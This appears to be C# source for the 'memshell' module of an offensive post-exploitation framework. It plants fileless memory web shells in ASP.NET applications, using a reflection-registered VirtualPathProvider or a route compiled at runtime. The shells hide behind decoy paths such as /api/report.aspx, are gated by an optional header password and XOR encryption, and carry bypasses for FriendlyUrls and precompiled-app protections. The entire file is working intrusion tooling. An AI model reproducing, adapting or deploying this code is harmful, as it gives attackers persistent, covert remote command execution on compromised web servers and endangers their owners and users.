using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class MemshellModule
    {
        public static byte[] RouteDispatch(byte[] request)
        {
            return Runtime.Dispatch(request);
        }

        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            bool hosted = false;
            try { hosted = HttpContext.Current != null; } catch (Exception) { }
            o["success"] = true;
            o["module"] = "memshell";
            o["typeName"] = "MemshellModule";
            o["runtime"] = "dotnet";
            o["methods"] = new string[] { "info", "inject", "addShell", "list", "listShell", "remove", "removeShell", "bypassFriendlyUrlRoute", "bypassPrecompiledApp" };
            o["types"] = new string[] { "vpp", "route" };
            o["protocol"] = "JSON over HTTP POST (optional XOR secretKey, optional header password)";
            o["hosted"] = hosted;
            List<object> active = new List<object>();
            List<WsDotnetVpp> mine = WsDotnetVpp.Snapshot();
            for (int i = 0; i < mine.Count; i++) active.Add(mine[i].RoutePath);
            o["active"] = active;
            return o;
        }

        public object inject(IDictionary<string, object> args) { return Inject(args); }
        public object addShell(IDictionary<string, object> args) { return Inject(args); }

        private static object Inject(IDictionary<string, object> args)
        {
            try
            {
                string type = Util.StrArg(args, new string[] { "type", "shellType", "kind", "mode" }, "vpp").Trim().ToLowerInvariant();
                if (type.Length == 0) type = "vpp";
                bool isRoute = type == "route" || type == "mvc" || type == "mvcroute" || type == "mvc_route";
                if (!isRoute && !(type == "vpp" || type == "virtualpathprovider" || type == "virtual_path_provider"))
                {
                    return PostEx3Util.Error("MEMESHELL_UNSUPPORTED_TYPE", "dotnet memshell supports type=vpp or type=route; got: " + type);
                }
                string url = Util.StrArg(args, new string[] { "urlPattern", "url", "path", "routePath", "route" }, isRoute ? "/api/report" : "/api/report.aspx").Trim();
                if (url.Length == 0) url = isRoute ? "/api/report" : "/api/report.aspx";
                if (!url.StartsWith("/")) url = "/" + url;
                if (!isRoute)
                {
                    int lastSlash = url.LastIndexOf('/');
                    if (url.IndexOf('.', lastSlash + 1) < 0)
                    {
                        url = url.TrimEnd('/') + ".aspx";
                    }
                }
                string password = Util.StrArg(args, new string[] { "password", "pass", "auth" }, "");
                string headerName = Util.StrArg(args, new string[] { "headerName", "header" }, "X-Report-Token");
                if (headerName.Length == 0) headerName = "X-Report-Token";
                string secretKey = Util.StrArg(args, new string[] { "secretKey", "key", "xorKey" }, "");
                if (isRoute)
                {
                    string rerr;
                    WsRouteRegistry.Entry rentry = WsRouteRegistry.Register(url, password, headerName, secretKey, out rerr);
                    if (rentry == null)
                    {
                        Dictionary<string, object> rr = PostEx3Util.Error("MEMESHELL_REGISTER", rerr ?? "route registration failed");
                        rr["urlPattern"] = url;
                        rr["type"] = "route";
                        return rr;
                    }
                    Dictionary<string, object> ro = new Dictionary<string, object>();
                    ro["success"] = true;
                    ro["module"] = "memshell";
                    ro["runtime"] = "dotnet";
                    ro["type"] = "route";
                    ro["urlPattern"] = url;
                    ro["headerName"] = headerName;
                    ro["password"] = password.Length > 0 ? password : "";
                    ro["authRequired"] = password.Length > 0;
                    ro["encrypted"] = secretKey.Length > 0;
                    ro["active"] = true;
                    ro["injected"] = new string[] { url };
                    ro["id"] = rentry.Id;
                    ro["message"] = "dotnet System.Web.Routing memory shell registered";
                    return ro;
                }
                WsDotnetVpp vpp = new WsDotnetVpp(url, password, headerName, secretKey);
                string err = WsDotnetVpp.Register(vpp);
                if (err != null && err.Length > 0)
                {
                    Dictionary<string, object> r = PostEx3Util.Error("MEMESHELL_REGISTER", err);
                    r["urlPattern"] = url;
                    return r;
                }
                Dictionary<string, object> o = new Dictionary<string, object>();
                o["success"] = true;
                o["module"] = "memshell";
                o["runtime"] = "dotnet";
                o["type"] = "vpp";
                o["urlPattern"] = url;
                o["headerName"] = headerName;
                o["password"] = password.Length > 0 ? password : "";
                o["authRequired"] = password.Length > 0;
                o["encrypted"] = secretKey.Length > 0;
                o["active"] = true;
                o["injected"] = new string[] { url };
                o["id"] = vpp.Id;
                o["message"] = "dotnet VirtualPathProvider memory shell registered";
                return o;
            }
            catch (Exception ex)
            {
                return PostEx3Util.Error("MEMESHELL_INJECT", PostEx3Util.RootMessage(ex));
            }
        }

        public object list(IDictionary<string, object> args) { return List(); }
        public object listShell(IDictionary<string, object> args) { return List(); }

        private static object List()
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            List<object> providers = new List<object>();
            try
            {
                List<WsDotnetVpp> mine = WsDotnetVpp.Snapshot();
                for (int i = 0; i < mine.Count; i++)
                {
                    WsDotnetVpp v = mine[i];
                    Dictionary<string, object> m = new Dictionary<string, object>();
                    m["id"] = v.Id;
                    m["type"] = "vpp";
                    m["urlPattern"] = v.RoutePath;
                    m["headerName"] = v.HeaderName;
                    m["authRequired"] = v.Password.Length > 0;
                    m["encrypted"] = v.SecretKey.Length > 0;
                    m["createdUtc"] = v.CreatedUtc.ToString("o");
                    providers.Add(m);
                }
                WsDotnetVpp.AppendChainInfo(providers);
                List<object> routes = WsRouteRegistry.List();
                o["success"] = true;
                o["module"] = "memshell";
                o["runtime"] = "dotnet";
                o["providers"] = providers;
                o["routes"] = routes;
                o["active"] = mine.Count > 0 || routes.Count > 0;
                o["count"] = providers.Count + routes.Count;
                return o;
            }
            catch (Exception ex)
            {
                return PostEx3Util.Error("MEMESHELL_LIST", PostEx3Util.RootMessage(ex));
            }
        }

        public object remove(IDictionary<string, object> args) { return Remove(args); }
        public object removeShell(IDictionary<string, object> args) { return Remove(args); }

        private static object Remove(IDictionary<string, object> args)
        {
            try
            {
                int id = (int)Util.LongArg(args, new string[] { "id", "targetId" }, -1);
                int targetIndex = (int)Util.LongArg(args, new string[] { "targetIndex", "index" }, -1);
                string targetFullName = Util.StrArg(args, new string[] { "targetFullName", "typeName", "type" }, "");
                string routeFlag = Util.StrArg(args, new string[] { "route", "kind" }, "").ToLowerInvariant();
                if (routeFlag == "route" || targetFullName.ToLowerInvariant().Contains("route"))
                {
                    string rerr;
                    string rinfo = WsRouteRegistry.Remove(id, targetIndex, targetFullName, out rerr);
                    if (rerr != null && rerr.Length > 0) return PostEx3Util.Error("MEMESHELL_REMOVE", rerr);
                    Dictionary<string, object> ro = new Dictionary<string, object>();
                    ro["success"] = true;
                    ro["module"] = "memshell";
                    ro["runtime"] = "dotnet";
                    ro["active"] = WsRouteRegistry.List().Count > 0 || WsDotnetVpp.Snapshot().Count > 0;
                    ro["removed"] = rinfo;
                    ro["message"] = "dotnet route memory shell removed";
                    return ro;
                }
                string err;
                string info = WsDotnetVpp.Remove(id, targetIndex, targetFullName, out err);
                if (err != null && err.Length > 0)
                {
                    return PostEx3Util.Error("MEMESHELL_REMOVE", err);
                }
                Dictionary<string, object> o = new Dictionary<string, object>();
                o["success"] = true;
                o["module"] = "memshell";
                o["runtime"] = "dotnet";
                o["active"] = WsDotnetVpp.Snapshot().Count > 0;
                o["removed"] = info;
                o["message"] = "dotnet memory shell removed";
                return o;
            }
            catch (Exception ex)
            {
                return PostEx3Util.Error("MEMESHELL_REMOVE", PostEx3Util.RootMessage(ex));
            }
        }

        public object bypassFriendlyUrlRoute(IDictionary<string, object> args)
        {
            try { return boolResult(WsDotnetVpp.BypassFriendlyUrlRoute()); }
            catch (Exception ex) { return PostEx3Util.Error("MEMESHELL_BYPASS", PostEx3Util.RootMessage(ex)); }
        }

        public object bypassPrecompiledApp(IDictionary<string, object> args)
        {
            try { return boolResult(WsDotnetVpp.BypassPrecompiledApp()); }
            catch (Exception ex) { return PostEx3Util.Error("MEMESHELL_BYPASS", PostEx3Util.RootMessage(ex)); }
        }

        private static object boolResult(string msg)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            bool ok = msg != null && msg.ToLowerInvariant().Contains("succes");
            o["success"] = ok;
            o["module"] = "memshell";
            o["output"] = msg ?? "";
            if (!ok) o["message"] = msg ?? "";
            return o;
        }
    }

    internal static class WsRouteRegistry
    {
        internal sealed class Entry
        {
            public int Id;
            public string Path;
            public object Route;
        }

        private static readonly object Sync = new object();
        private static readonly List<Entry> Entries = new List<Entry>();
        private static int NextId = 0;
        private static Type RouteType;
        private static Type RouteTableType;

        private static bool EnsureCompiled(out string err)
        {
            err = "";
            if (RouteType != null && RouteTableType != null) return true;
            try
            {
                Type routeBase = Type.GetType("System.Web.Routing.RouteBase, System.Web", false);
                if (routeBase == null) routeBase = Type.GetType("System.Web.Routing.RouteBase, System.Web.Routing", false);
                if (routeBase == null)
                {
                    foreach (Assembly a in AppDomain.CurrentDomain.GetAssemblies())
                    {
                        Type t = a.GetType("System.Web.Routing.RouteBase", false);
                        if (t != null) { routeBase = t; break; }
                    }
                }
                if (routeBase == null) { err = "System.Web.Routing is not available (MVC/RouteTable not loaded)"; return false; }
                RouteTableType = routeBase.Assembly.GetType("System.Web.Routing.RouteTable", false);
                if (RouteTableType == null) { err = "System.Web.Routing.RouteTable not found"; return false; }
                string src =
                    "using System; using System.IO; using System.Reflection; using System.Web; using System.Web.Routing;\n" +
                    "public sealed class WsRouteShell : RouteBase {\n" +
                    " public string path; public string password; public string headerName; public string secretKey;\n" +
                    " public override RouteData GetRouteData(HttpContextBase httpContext) {\n" +
                    "  try {\n" +
                    "   HttpContext ctx = HttpContext.Current; if (ctx == null) return null;\n" +
                    "   HttpRequest req = ctx.Request;\n" +
                    "   if (!string.Equals(req.Path, path, StringComparison.OrdinalIgnoreCase)) return null;\n" +
                    "   if (!string.Equals(req.HttpMethod, \"POST\", StringComparison.OrdinalIgnoreCase)) return null;\n" +
                    "   if (password != null && password.Length > 0 && !string.Equals(req.Headers[headerName], password, StringComparison.Ordinal)) return null;\n" +
                    "   MemoryStream ms = new MemoryStream(); byte[] buf = new byte[4096]; int n;\n" +
                    "   while ((n = req.InputStream.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);\n" +
                    "   byte[] body = ms.ToArray();\n" +
                    "   if (secretKey != null && secretKey.Length > 0 && body.Length > 0) { byte[] k = System.Text.Encoding.UTF8.GetBytes(secretKey); for (int i = 0; i < body.Length; i++) body[i] = (byte)(body[i] ^ k[i % k.Length]); }\n" +
                    "   Type dispatcher = null;\n" +
                    "   foreach (Assembly a in AppDomain.CurrentDomain.GetAssemblies()) { dispatcher = a.GetType(\"Kx7Qm.MemshellModule\", false); if (dispatcher != null) break; }\n" +
                    "   if (dispatcher == null) return null;\n" +
                    "   MethodInfo m = dispatcher.GetMethod(\"RouteDispatch\", BindingFlags.Public | BindingFlags.Static);\n" +
                    "   byte[] resp = (byte[])m.Invoke(null, new object[] { body });\n" +
                    "   ctx.Response.StatusCode = 200; ctx.Response.ContentType = \"application/json; charset=utf-8\";\n" +
                    "   ctx.Response.AddHeader(\"Cache-Control\", \"no-store\");\n" +
                    "   if (resp != null && resp.Length > 0) ctx.Response.BinaryWrite(resp);\n" +
                    "   ctx.Response.Flush();\n" +
                    "   try { ctx.Response.End(); } catch (Exception) { }\n" +
                    "   return null;\n" +
                    "  } catch (Exception) { return null; }\n" +
                    " }\n" +
                    " public override VirtualPathData GetVirtualPath(RequestContext requestContext, RouteValueDictionary values) { return null; }\n" +
                    "}\n";
                List<string> refs = new List<string>();
                refs.Add(typeof(object).Assembly.Location);
                refs.Add(typeof(System.Collections.Specialized.NameValueCollection).Assembly.Location);
                refs.Add(typeof(HttpContext).Assembly.Location);
                try { if (!string.IsNullOrEmpty(routeBase.Assembly.Location)) refs.Add(routeBase.Assembly.Location); } catch (Exception) { }
                CSharpCodeProvider provider = new CSharpCodeProvider();
                ICodeCompiler compiler = provider.CreateCompiler();
                CompilerParameters cp = new CompilerParameters();
                cp.GenerateInMemory = true;
                cp.GenerateExecutable = false;
                cp.IncludeDebugInformation = false;
                cp.CompilerOptions = "/optimize+ /target:library";
                for (int i = 0; i < refs.Count; i++)
                {
                    if (!string.IsNullOrEmpty(refs[i])) { try { cp.ReferencedAssemblies.Add(refs[i]); } catch (Exception) { } }
                }
                CompilerResults cr = compiler.CompileAssemblyFromSource(cp, src);
                if (cr.Errors.HasErrors || cr.CompiledAssembly == null)
                {
                    string msg = "";
                    for (int i = 0; i < cr.Errors.Count; i++) if (!cr.Errors[i].IsWarning) msg += cr.Errors[i].ErrorText + "; ";
                    err = "route compile failed: " + msg;
                    return false;
                }
                RouteType = cr.CompiledAssembly.GetType("WsRouteShell", true);
                return true;
            }
            catch (Exception ex)
            {
                err = PostEx3Util.RootMessage(ex);
                return false;
            }
        }

        public static Entry Register(string path, string password, string headerName, string secretKey, out string err)
        {
            err = "";
            if (!EnsureCompiled(out err)) return null;
            try
            {
                object route = Activator.CreateInstance(RouteType);
                RouteType.GetField("path").SetValue(route, path);
                RouteType.GetField("password").SetValue(route, password ?? "");
                RouteType.GetField("headerName").SetValue(route, headerName ?? "X-Report-Token");
                RouteType.GetField("secretKey").SetValue(route, secretKey ?? "");
                PropertyInfo routesProp = RouteTableType.GetProperty("Routes", BindingFlags.Static | BindingFlags.Public);
                object routes = routesProp.GetValue(null, null);
                MethodInfo insert = routes.GetType().GetMethod("Insert", new Type[] { typeof(int), RouteType.BaseType });
                if (insert == null)
                {
                    MethodInfo[] ms = routes.GetType().GetMethods();
                    for (int i = 0; i < ms.Length; i++)
                    {
                        if (ms[i].Name == "Insert" && ms[i].GetParameters().Length == 2) { insert = ms[i]; break; }
                    }
                }
                if (insert != null) insert.Invoke(routes, new object[] { 0, route });
                else routes.GetType().GetMethod("Add").Invoke(routes, new object[] { route });
                Entry e = new Entry();
                lock (Sync)
                {
                    NextId++;
                    e.Id = NextId;
                    e.Path = path;
                    e.Route = route;
                    Entries.Add(e);
                }
                return e;
            }
            catch (Exception ex)
            {
                err = PostEx3Util.RootMessage(ex);
                return null;
            }
        }

        public static List<object> List()
        {
            List<object> list = new List<object>();
            lock (Sync)
            {
                for (int i = 0; i < Entries.Count; i++)
                {
                    Dictionary<string, object> m = new Dictionary<string, object>();
                    m["id"] = Entries[i].Id;
                    m["type"] = "route";
                    m["urlPattern"] = Entries[i].Path;
                    m["index"] = i;
                    list.Add(m);
                }
            }
            return list;
        }

        public static string Remove(int id, int index, string typeName, out string err)
        {
            err = "";
            try
            {
                Entry target = null;
                lock (Sync)
                {
                    for (int i = 0; i < Entries.Count; i++)
                    {
                        if (id >= 0 ? Entries[i].Id == id : (index >= 0 ? i == index : target == null))
                        {
                            target = Entries[i];
                            if (id >= 0 || index >= 0) break;
                        }
                    }
                    if (target == null) { err = "no route memory shell found"; return ""; }
                    Entries.Remove(target);
                }
                if (RouteTableType != null)
                {
                    PropertyInfo routesProp = RouteTableType.GetProperty("Routes", BindingFlags.Static | BindingFlags.Public);
                    object routes = routesProp.GetValue(null, null);
                    MethodInfo rm = routes.GetType().GetMethod("Remove", new Type[] { typeof(object) });
                    if (rm != null) rm.Invoke(routes, new object[] { target.Route });
                    else routes.GetType().GetMethod("RemoveAt").Invoke(routes, new object[] { 0 });
                }
                return target.Path + " (route #" + target.Id + ")";
            }
            catch (Exception ex)
            {
                err = PostEx3Util.RootMessage(ex);
                return "";
            }
        }
    }

    public sealed class WsDotnetVpp : VirtualPathProvider
    {
        private static readonly object Sync = new object();
        private static readonly List<WsDotnetVpp> Instances = new List<WsDotnetVpp>();
        private static int NextId = 0;

        public readonly int Id;
        public readonly string RoutePath;
        public readonly string Password;
        public readonly string HeaderName;
        public readonly string SecretKey;
        public readonly DateTime CreatedUtc = DateTime.UtcNow;

        public WsDotnetVpp(string routePath, string password, string headerName, string secretKey)
        {
            lock (Sync)
            {
                NextId++;
                Id = NextId;
            }
            RoutePath = NormalizeRoute(routePath);
            Password = password ?? "";
            HeaderName = string.IsNullOrEmpty(headerName) ? "X-Report-Token" : headerName;
            SecretKey = secretKey ?? "";
        }

        private static string NormalizeRoute(string route)
        {
            string r = (route ?? "").Trim();
            if (r.Length == 0) r = "/api/report.aspx";
            if (!r.StartsWith("/")) r = "/" + r;
            while (r.Length > 1 && r.EndsWith("/")) r = r.Substring(0, r.Length - 1);
            return r;
        }

        public static List<WsDotnetVpp> Snapshot()
        {
            lock (Sync)
            {
                return new List<WsDotnetVpp>(Instances);
            }
        }

        public static string Register(WsDotnetVpp vpp)
        {
            try
            {
                MethodInfo m = typeof(HostingEnvironment).GetMethod("RegisterVirtualPathProvider", BindingFlags.Static | BindingFlags.Public);
                if (m == null)
                {
                    m = typeof(HostingEnvironment).GetMethod("RegisterVirtualPathProviderInternal", BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic);
                }
                if (m == null)
                {
                    return "HostingEnvironment.RegisterVirtualPathProvider not found";
                }
                m.Invoke(null, new object[] { vpp });
                lock (Sync)
                {
                    Instances.Add(vpp);
                }
                return "";
            }
            catch (Exception ex)
            {
                return PostEx3Util.RootMessage(ex);
            }
        }

        private static VirtualPathProvider PreviousOf(VirtualPathProvider vpp)
        {
            if (vpp == null) return null;
            try
            {
                FieldInfo f = typeof(VirtualPathProvider).GetField("_previous", BindingFlags.Instance | BindingFlags.NonPublic);
                if (f != null) return (VirtualPathProvider)f.GetValue(vpp);
            }
            catch (Exception) { }
            return null;
        }

        public static void AppendChainInfo(List<object> providers)
        {
            try
            {
                VirtualPathProvider cur = HostingEnvironment.VirtualPathProvider;
                int idx = 0;
                Dictionary<int, bool> seen = new Dictionary<int, bool>();
                while (cur != null && idx < 100)
                {
                    int hash = cur.GetHashCode();
                    if (seen.ContainsKey(hash)) break;
                    seen[hash] = true;
                    Dictionary<string, object> m = new Dictionary<string, object>();
                    m["index"] = idx;
                    m["typeName"] = cur.GetType().FullName;
                    m["assembly"] = cur.GetType().Assembly.FullName;
                    m["dotnetMemshell"] = cur is WsDotnetVpp;
                    providers.Add(m);
                    cur = PreviousOf(cur);
                    idx++;
                }
            }
            catch (Exception) { }
        }

        public static string Remove(int id, int targetIndex, string targetFullName, out string err)
        {
            err = "";
            try
            {
                VirtualPathProvider head = HostingEnvironment.VirtualPathProvider;
                if (head == null)
                {
                    err = "no VirtualPathProvider registered";
                    return "";
                }
                VirtualPathProvider prev = null;
                VirtualPathProvider cur = head;
                int idx = 0;
                Dictionary<int, bool> seen = new Dictionary<int, bool>();
                while (cur != null && idx < 100)
                {
                    int hash = cur.GetHashCode();
                    if (seen.ContainsKey(hash)) break;
                    seen[hash] = true;
                    VirtualPathProvider next = PreviousOf(cur);
                    bool match = false;
                    WsDotnetVpp mine = cur as WsDotnetVpp;
                    if (id >= 0) match = mine != null && mine.Id == id;
                    else if (targetIndex >= 0) match = idx == targetIndex && (targetFullName.Length == 0 || typeMatches(cur, targetFullName));
                    else match = mine != null;
                    if (match)
                    {
                        if (next == null && prev == null)
                        {
                            err = "Currently only one VirtualPathProvider cannot be removed (would cause outage)";
                            return "";
                        }
                        if (prev != null)
                        {
                            FieldInfo pf = typeof(VirtualPathProvider).GetField("_previous", BindingFlags.Instance | BindingFlags.NonPublic);
                            if (pf == null) { err = "VirtualPathProvider._previous not found"; return ""; }
                            pf.SetValue(prev, next);
                        }
                        else
                        {
                            FieldInfo envField = typeof(HostingEnvironment).GetField("_theHostingEnvironment", BindingFlags.Static | BindingFlags.NonPublic);
                            FieldInfo vppField = typeof(HostingEnvironment).GetField("_virtualPathProvider", BindingFlags.Instance | BindingFlags.NonPublic);
                            object envObj = envField != null ? envField.GetValue(null) : null;
                            if (envObj != null && vppField != null) vppField.SetValue(envObj, next);
                        }
                        if (mine != null)
                        {
                            lock (Sync)
                            {
                                Instances.Remove(mine);
                            }
                        }
                        return mine != null ? (mine.RoutePath + " (#" + mine.Id + ")") : cur.GetType().FullName;
                    }
                    prev = cur;
                    cur = next;
                    idx++;
                }
                err = "No corresponding VirtualPathProvider found";
                return "";
            }
            catch (Exception ex)
            {
                err = PostEx3Util.RootMessage(ex);
                return "";
            }
        }

        private static bool typeMatches(VirtualPathProvider vpp, string name)
        {
            string full = vpp.GetType().FullName ?? "";
            if (full.Equals(name, StringComparison.OrdinalIgnoreCase)) return true;
            if (full.Trim().Equals(name.Trim(), StringComparison.OrdinalIgnoreCase)) return true;
            return vpp.GetType().Name.Equals(name, StringComparison.OrdinalIgnoreCase);
        }

        public static string BypassFriendlyUrlRoute()
        {
            Type type = typeof(HttpContext).Assembly.GetType("System.Web.Routing.RouteTable");
            if (type == null) return "Type System.Web.Routing.RouteTable could not be found";
            PropertyInfo property = type.GetProperty("Routes");
            if (property == null) return "MemberInfo System.Web.Routing.RouteTable.Routes could not be found";
            object routes = property.GetValue(null, null);
            if (routes == null) return "Value System.Web.Routing.RouteTable.Routes could not be found";
            object en = routes.GetType().GetMethod("GetEnumerator").Invoke(routes, null);
            MethodInfo moveNext = en.GetType().GetMethod("MoveNext");
            PropertyInfo currentProp = en.GetType().GetProperty("Current");
            int changed = 0;
            while ((bool)moveNext.Invoke(en, null))
            {
                object r = currentProp.GetValue(en, null);
                if (r == null) continue;
                if ("Microsoft.AspNet.FriendlyUrls.FriendlyUrlRoute".Equals(r.GetType().FullName))
                {
                    PropertyInfo settingsProp = r.GetType().GetProperty("Settings", BindingFlags.Instance | BindingFlags.Public);
                    if (settingsProp != null)
                    {
                        object settings = r.GetType().Assembly.CreateInstance("Microsoft.AspNet.FriendlyUrls.FriendlyUrlSettings");
                        if (settings != null)
                        {
                            PropertyInfo auto = settings.GetType().GetProperty("AutoRedirectMode");
                            if (auto != null) { auto.SetValue(settings, 2, null); settingsProp.SetValue(r, settings, null); changed++; }
                        }
                    }
                }
            }
            return changed > 0 ? "succesfully!" : "FriendlyUrlRoute not found";
        }

        public static string BypassPrecompiledApp()
        {
            Type bm = typeof(System.Web.Compilation.BuildManager);
            PropertyInfo property = bm.GetProperty("IsPrecompiledApp", BindingFlags.Instance | BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.GetProperty | BindingFlags.SetProperty);
            if (property == null) return "PropertyInfo System.Web.Compilation.BuildManager.IsPrecompiledApp could not be found";
            if ((bool)property.GetValue(null, null))
            {
                FieldInfo envField = bm.GetField("_theBuildManager", BindingFlags.Static | BindingFlags.NonPublic);
                FieldInfo computed = bm.GetField("_isPrecompiledAppComputed", BindingFlags.Instance | BindingFlags.NonPublic);
                FieldInfo flag = bm.GetField("_isPrecompiledApp", BindingFlags.Instance | BindingFlags.NonPublic);
                if (envField != null && computed != null && flag != null)
                {
                    object obj = envField.GetValue(null);
                    if (obj != null)
                    {
                        computed.SetValue(obj, true);
                        flag.SetValue(obj, false);
                    }
                }
            }
            return "succesfully!";
        }

        // ---- VirtualPathProvider overrides ----

        public override bool FileExists(string virtualPath)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.FileExists(virtualPath) : false;
        }

        public override bool DirectoryExists(string virtualDir)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.DirectoryExists(virtualDir) : false;
        }

        public override VirtualFile GetFile(string virtualPath)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.GetFile(virtualPath) : null;
        }

        public override VirtualDirectory GetDirectory(string virtualDir)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.GetDirectory(virtualDir) : null;
        }

        public override string CombineVirtualPaths(string basePath, string relativePath)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.CombineVirtualPaths(basePath, relativePath) : basePath;
        }

        public override CacheDependency GetCacheDependency(string virtualPath, IEnumerable virtualPathDependencies, DateTime utcStart)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.GetCacheDependency(virtualPath, virtualPathDependencies, utcStart) : null;
        }

        public override string GetCacheKey(string virtualPath)
        {
            HttpContext ctx = HttpContext.Current;
            if (ctx != null && ctx.Request != null && Matches(ctx.Request))
            {
                HandleRequest(ctx);
            }
            VirtualPathProvider prev = base.Previous;
            if (prev != null) return prev.GetCacheKey(virtualPath);
            return virtualPath;
        }

        private bool Matches(HttpRequest req)
        {
            string p = (req.Path ?? "").Trim();
            if (p.Length == 0) return false;
            if (p.Equals(RoutePath, StringComparison.OrdinalIgnoreCase)) return true;
            if (p.StartsWith(RoutePath + "/", StringComparison.OrdinalIgnoreCase)) return true;
            if (p.EndsWith(RoutePath, StringComparison.OrdinalIgnoreCase))
            {
                int idx = p.Length - RoutePath.Length;
                if (idx > 0 && p[idx - 1] == '/') return true;
            }
            return false;
        }

        private void HandleRequest(HttpContext ctx)
        {
            HttpRequest req = ctx.Request;
            HttpResponse resp = ctx.Response;
            try
            {
                if (!string.Equals(req.HttpMethod, "POST", StringComparison.OrdinalIgnoreCase))
                {
                    WriteResponse(resp, 405, Encoding.UTF8.GetBytes("{\"ok\":false,\"code\":\"METHOD_NOT_ALLOWED\",\"err\":\"POST required\"}"));
                    EndResponse(ctx);
                    return;
                }
                if (Password.Length > 0)
                {
                    string hv = req.Headers[HeaderName];
                    if (hv == null)
                    {
                        try { hv = req.Headers[HeaderName.ToLowerInvariant()]; } catch (Exception) { }
                    }
                    if (hv == null || !string.Equals(hv.Trim(), Password, StringComparison.Ordinal))
                    {
                        WriteResponse(resp, 403, Encoding.UTF8.GetBytes("{\"ok\":false,\"code\":\"FORBIDDEN\",\"err\":\"invalid bind header\"}"));
                        EndResponse(ctx);
                        return;
                    }
                }
                byte[] body = ReadBody(req);
                if (body == null) body = new byte[0];
                if (SecretKey.Length > 0 && body.Length > 0)
                {
                    body = PostEx3Util.Xor(body, Encoding.UTF8.GetBytes(SecretKey));
                }
                byte[] outBytes = Runtime.Dispatch(body);
                WriteResponse(resp, 200, outBytes);
                EndResponse(ctx);
            }
            catch (Exception ex)
            {
                try
                {
                    WriteResponse(resp, 500, Encoding.UTF8.GetBytes("{\"ok\":false,\"code\":\"VPP_ERROR\",\"err\":\"" + EscapeJson(PostEx3Util.RootMessage(ex)) + "\"}"));
                }
                catch (Exception) { }
                EndResponse(ctx);
            }
        }

        private static byte[] ReadBody(HttpRequest req)
        {
            try
            {
                string ct = req.ContentType ?? "";
                if (ct.IndexOf("application/x-www-form-urlencoded", StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    try
                    {
                        string node = req.Form["wsnode"];
                        if (!string.IsNullOrEmpty(node))
                        {
                            try { return Wb64.Decode(node); }
                            catch (Exception) { return Encoding.UTF8.GetBytes(node); }
                        }
                    }
                    catch (Exception) { }
                }
                Stream s = req.InputStream;
                if (s == null) return new byte[0];
                MemoryStream ms = new MemoryStream();
                byte[] buf = new byte[4096];
                int n;
                while ((n = s.Read(buf, 0, buf.Length)) > 0)
                {
                    if (n > 0) ms.Write(buf, 0, n);
                }
                return ms.ToArray();
            }
            catch (Exception)
            {
                return new byte[0];
            }
        }

        private static void WriteResponse(HttpResponse resp, int status, byte[] data)
        {
            resp.StatusCode = status;
            resp.ContentType = "application/json; charset=utf-8";
            resp.AddHeader("Cache-Control", "no-store");
            if (data != null && data.Length > 0) resp.BinaryWrite(data);
        }

        private static void EndResponse(HttpContext ctx)
        {
            try { ctx.Response.Flush(); } catch (Exception) { }
            try
            {
                ctx.ApplicationInstance.CompleteRequest();
            }
            catch (Exception) { }
            try { ctx.Response.End(); } catch (Exception) { }
        }

        private static string EscapeJson(string s)
        {
            if (s == null) return "";
            return s.Replace("\\", "\\\\").Replace("\"", "\\\"").Replace("\r", " ").Replace("\n", " ");
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("memshell", new MemshellModule());
        }
    }
}
